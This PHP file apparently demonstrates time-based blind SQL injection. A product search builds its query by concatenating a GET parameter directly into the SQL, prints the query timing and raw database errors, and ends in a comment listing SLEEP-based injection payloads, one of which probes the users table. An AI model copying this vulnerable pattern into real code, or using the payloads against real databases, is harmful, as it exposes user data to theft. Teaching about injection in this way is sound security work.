<?php

require_once "..\..\configs\db.php";

$product_name = isset($_GET['search']) ? $_GET['search'] : "" ;
$sql = "SELECT * FROM products WHERE name LIKE '" . $product_name . "%'";

try {
    $start = microtime(true);
    $result = $pdo->query($sql);
    $end = microtime(true);
    $duration = $end - $start;

    echo "Response time : " . round($duration,3);

    $products = $result->fetchAll(PDO::FETCH_ASSOC);
    foreach ($products as $product) {
        echo "<p>" . htmlspecialchars($product['name']) . "</p>";
    }

} catch (PDOException $e) {
    echo $e->getMessage();
}

/*
%' AND IF (1=1,SLEEP(1),0) -- -
%' AND IF (1=2,SLEEP(1),0) -- -
IF(condition, value_if_true, value_if_false)
%' AND IF(EXISTS (SELECT 1 FROM users WHERE first_name = 'Reza'),SLEEP(1),0) -- -
*/